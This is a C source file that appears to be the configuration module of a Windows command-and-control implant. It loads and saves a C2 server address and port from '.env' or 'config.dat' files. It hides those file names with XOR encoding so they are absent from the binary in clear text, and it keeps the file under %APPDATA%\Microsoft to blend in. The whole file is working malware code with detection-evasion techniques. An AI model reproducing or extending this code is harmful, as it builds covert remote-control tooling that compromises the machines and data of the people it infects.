#include "config.h"

#include <windows.h>
#include <shlobj.h>
#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/** Fallback directory when %APPDATA% is unavailable. */
#define CONFIG_FALLBACK_DIR "C:\\Windows\\Temp"

/*
 * Obfuscated config filenames (XOR 0x5A), decoded at runtime so the config
 * file names never appear in clear text in the binary.
 */
enum { CONFIG_STR_KEY = 0x5A };

static const unsigned char CONFIG_E_DAT[10] = {0x39, 0x35, 0x34, 0x3C, 0x33, 0x3D,
                                               0x74, 0x3E, 0x3B, 0x2E};
static const unsigned char CONFIG_E_ENV[4] = {0x74, 0x3F, 0x34, 0x2C};

static void config_decode(char *out, const unsigned char *encoded, size_t len) {
    for (size_t i = 0U; i < len; i++) {
        out[i] = (char)(encoded[i] ^ CONFIG_STR_KEY);
    }
    out[len] = '\0';
}

static bool config_is_valid_port(long port) {
    return port > 0L && port <= (long)CONFIG_PORT_MAX;
}

static bool config_copy_string(char *dst, size_t dst_len, const char *src) {
    if (dst == NULL || dst_len == 0U || src == NULL) {
        return false;
    }

    const int written = snprintf(dst, dst_len, "%s", src);
    return written >= 0 && (size_t)written < dst_len;
}

static config_status_e config_join_path(char *out, size_t out_len, const char *dir,
                                        const char *name) {
    if (out == NULL || out_len == 0U || dir == NULL || name == NULL) {
        return CONFIG_ERR_PARAM;
    }

    const int written = snprintf(out, out_len, "%s\\%s", dir, name);
    if (written < 0 || (size_t)written >= out_len) {
        return CONFIG_ERR_PARAM;
    }

    return CONFIG_OK;
}

static char *config_trim(char *text) {
    if (text == NULL) {
        return NULL;
    }

    while (*text == ' ' || *text == '\t' || *text == '\r' || *text == '\n') {
        text++;
    }

    char *end = text + strlen(text);
    while (end > text &&
           (end[-1] == ' ' || end[-1] == '\t' || end[-1] == '\r' || end[-1] == '\n')) {
        end--;
        *end = '\0';
    }

    return text;
}

static void config_strip_quotes(char *value) {
    if (value == NULL) {
        return;
    }

    const size_t len = strlen(value);
    if (len < (size_t)CONFIG_QUOTE_LEN) {
        return;
    }

    const bool double_quoted = value[0] == '"' && value[len - 1U] == '"';
    const bool single_quoted = value[0] == '\'' && value[len - 1U] == '\'';
    if (!double_quoted && !single_quoted) {
        return;
    }

    memmove(value, value + 1, len - (size_t)CONFIG_QUOTE_LEN);
    value[len - (size_t)CONFIG_QUOTE_LEN] = '\0';
}

static bool config_parse_port(const char *text, int *port_out) {
    if (text == NULL || port_out == NULL) {
        return false;
    }

    errno = 0;
    char *end = NULL;
    const long value = strtol(text, &end, 10);
    if (errno != 0 || end == text || *end != '\0' || !config_is_valid_port(value)) {
        return false;
    }

    *port_out = (int)value;
    return true;
}

static bool config_parse_env_line(char *line, char *host, size_t host_len, bool *has_host,
                                  int *port) {
    char *current = config_trim(line);
    if (current == NULL || *current == '\0' || *current == '#') {
        return true;
    }

    char *separator = strchr(current, '=');
    if (separator == NULL) {
        return true;
    }

    *separator = '\0';
    char *key = config_trim(current);
    char *value = config_trim(separator + 1);
    if (key == NULL || value == NULL) {
        return false;
    }

    config_strip_quotes(value);

    if (_stricmp(key, "C2_HOST") == 0 || _stricmp(key, "C2_IP") == 0) {
        if (!config_copy_string(host, host_len, value)) {
            return false;
        }
        *has_host = true;
    } else if (_stricmp(key, "C2_PORT") == 0) {
        int parsed_port = 0;
        if (config_parse_port(value, &parsed_port)) {
            *port = parsed_port;
        }
    }

    return true;
}

static config_status_e config_dir_appdata(char *out, size_t out_len) {
    if (out == NULL || out_len == 0U) {
        return CONFIG_ERR_PARAM;
    }

    char appdata[CONFIG_PATH_MAX] = {0};
    if (SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, appdata))) {
        return config_join_path(out, out_len, appdata, "Microsoft");
    }

    return config_copy_string(out, out_len, CONFIG_FALLBACK_DIR) ? CONFIG_OK : CONFIG_ERR_PARAM;
}

config_status_e config_get_path(char *path, size_t max_len) {
    char dir[CONFIG_PATH_MAX] = {0};

    if (config_dir_appdata(dir, sizeof(dir)) != CONFIG_OK) {
        return CONFIG_ERR_PARAM;
    }

    char name[16] = {0};
    config_decode(name, CONFIG_E_DAT, sizeof(CONFIG_E_DAT));
    return config_join_path(path, max_len, dir, name);
}

config_status_e config_load_at(const char *path, char *ip_out, size_t ip_len, int *port_out) {
    if (path == NULL || ip_out == NULL || ip_len == 0U || port_out == NULL) {
        return CONFIG_ERR_PARAM;
    }

    FILE *file = fopen(path, "r");
    if (file == NULL) {
        return CONFIG_ERR_IO;
    }

    char ip[CONFIG_IP_MAX] = {0};
    int port = 0;
    const int scanned = fscanf(file, "%63s %d", ip, &port);
    fclose(file);

    if (scanned != 2 || !config_is_valid_port((long)port)) {
        return CONFIG_ERR_FORMAT;
    }

    if (!config_copy_string(ip_out, ip_len, ip)) {
        return CONFIG_ERR_PARAM;
    }

    *port_out = port;
    return CONFIG_OK;
}

config_status_e config_load_env(const char *dir, char *ip_out, size_t ip_len, int *port_out) {
    if (dir == NULL || ip_out == NULL || ip_len == 0U || port_out == NULL) {
        return CONFIG_ERR_PARAM;
    }

    char path[CONFIG_PATH_MAX] = {0};
    char name[8] = {0};
    config_decode(name, CONFIG_E_ENV, sizeof(CONFIG_E_ENV));
    if (config_join_path(path, sizeof(path), dir, name) != CONFIG_OK) {
        return CONFIG_ERR_PARAM;
    }

    FILE *file = fopen(path, "r");
    if (file == NULL) {
        return CONFIG_ERR_IO;
    }

    char host[CONFIG_IP_MAX] = {0};
    int port = CONFIG_PORT_DEFAULT;
    bool has_host = false;
    char line[CONFIG_LINE_MAX];

    while (fgets(line, sizeof(line), file) != NULL) {
        if (!config_parse_env_line(line, host, sizeof(host), &has_host, &port)) {
            fclose(file);
            return CONFIG_ERR_FORMAT;
        }
    }
    fclose(file);

    if (!has_host || !config_is_valid_port((long)port)) {
        return CONFIG_ERR_FORMAT;
    }

    if (!config_copy_string(ip_out, ip_len, host)) {
        return CONFIG_ERR_PARAM;
    }

    *port_out = port;
    return CONFIG_OK;
}

config_status_e config_load_path(const char *dir, char *ip_out, size_t ip_len, int *port_out) {
    if (dir == NULL) {
        return CONFIG_ERR_PARAM;
    }

    char path[CONFIG_PATH_MAX] = {0};
    char name[16] = {0};
    config_decode(name, CONFIG_E_DAT, sizeof(CONFIG_E_DAT));
    if (config_join_path(path, sizeof(path), dir, name) != CONFIG_OK) {
        return CONFIG_ERR_PARAM;
    }

    return config_load_at(path, ip_out, ip_len, port_out);
}

config_status_e config_load(char *ip_out, size_t ip_len, int *port_out) {
    char path[CONFIG_PATH_MAX] = {0};

    if (config_get_path(path, sizeof(path)) != CONFIG_OK) {
        return CONFIG_ERR_PARAM;
    }

    return config_load_at(path, ip_out, ip_len, port_out);
}

config_status_e config_load_any(const char *dir, char *ip_out, size_t ip_len, int *port_out) {
    if (ip_out == NULL || ip_len == 0U || port_out == NULL) {
        return CONFIG_ERR_PARAM;
    }

    if (dir != NULL && dir[0] != '\0') {
        if (config_load_env(dir, ip_out, ip_len, port_out) == CONFIG_OK) {
            return CONFIG_OK;
        }
        if (config_load_path(dir, ip_out, ip_len, port_out) == CONFIG_OK) {
            return CONFIG_OK;
        }
    }

    char appdata_dir[CONFIG_PATH_MAX] = {0};
    if (config_dir_appdata(appdata_dir, sizeof(appdata_dir)) == CONFIG_OK) {
        if (config_load_env(appdata_dir, ip_out, ip_len, port_out) == CONFIG_OK) {
            return CONFIG_OK;
        }
    }

    return config_load(ip_out, ip_len, port_out);
}

config_status_e config_save(const char *ip, int port) {
    char path[CONFIG_PATH_MAX] = {0};

    if (config_get_path(path, sizeof(path)) != CONFIG_OK) {
        return CONFIG_ERR_PARAM;
    }

    if (ip == NULL || ip[0] == '\0' || !config_is_valid_port((long)port)) {
        return CONFIG_ERR_PARAM;
    }

    FILE *file = fopen(path, "w");
    if (file == NULL) {
        return CONFIG_ERR_IO;
    }

    const int written = fprintf(file, "%s %d\n", ip, port);
    fclose(file);
    return written >= 0 ? CONFIG_OK : CONFIG_ERR_IO;
}

config_status_e config_save_path(const char *dir, const char *ip, int port) {
    if (dir == NULL || ip == NULL || ip[0] == '\0' || !config_is_valid_port((long)port)) {
        return CONFIG_ERR_PARAM;
    }

    char path[CONFIG_PATH_MAX] = {0};
    char name[16] = {0};
    config_decode(name, CONFIG_E_DAT, sizeof(CONFIG_E_DAT));
    if (config_join_path(path, sizeof(path), dir, name) != CONFIG_OK) {
        return CONFIG_ERR_PARAM;
    }

    FILE *file = fopen(path, "w");
    if (file == NULL) {
        return CONFIG_ERR_IO;
    }

    const int written = fprintf(file, "%s %d\n", ip, port);
    fclose(file);
    return written >= 0 ? CONFIG_OK : CONFIG_ERR_IO;
}

config_status_e config_remove(void) {
    char path[CONFIG_PATH_MAX] = {0};

    if (config_get_path(path, sizeof(path)) != CONFIG_OK) {
        return CONFIG_ERR_PARAM;
    }

    if (remove(path) == 0 || errno == ENOENT) {
        return CONFIG_OK;
    }

    return CONFIG_ERR_IO;
}
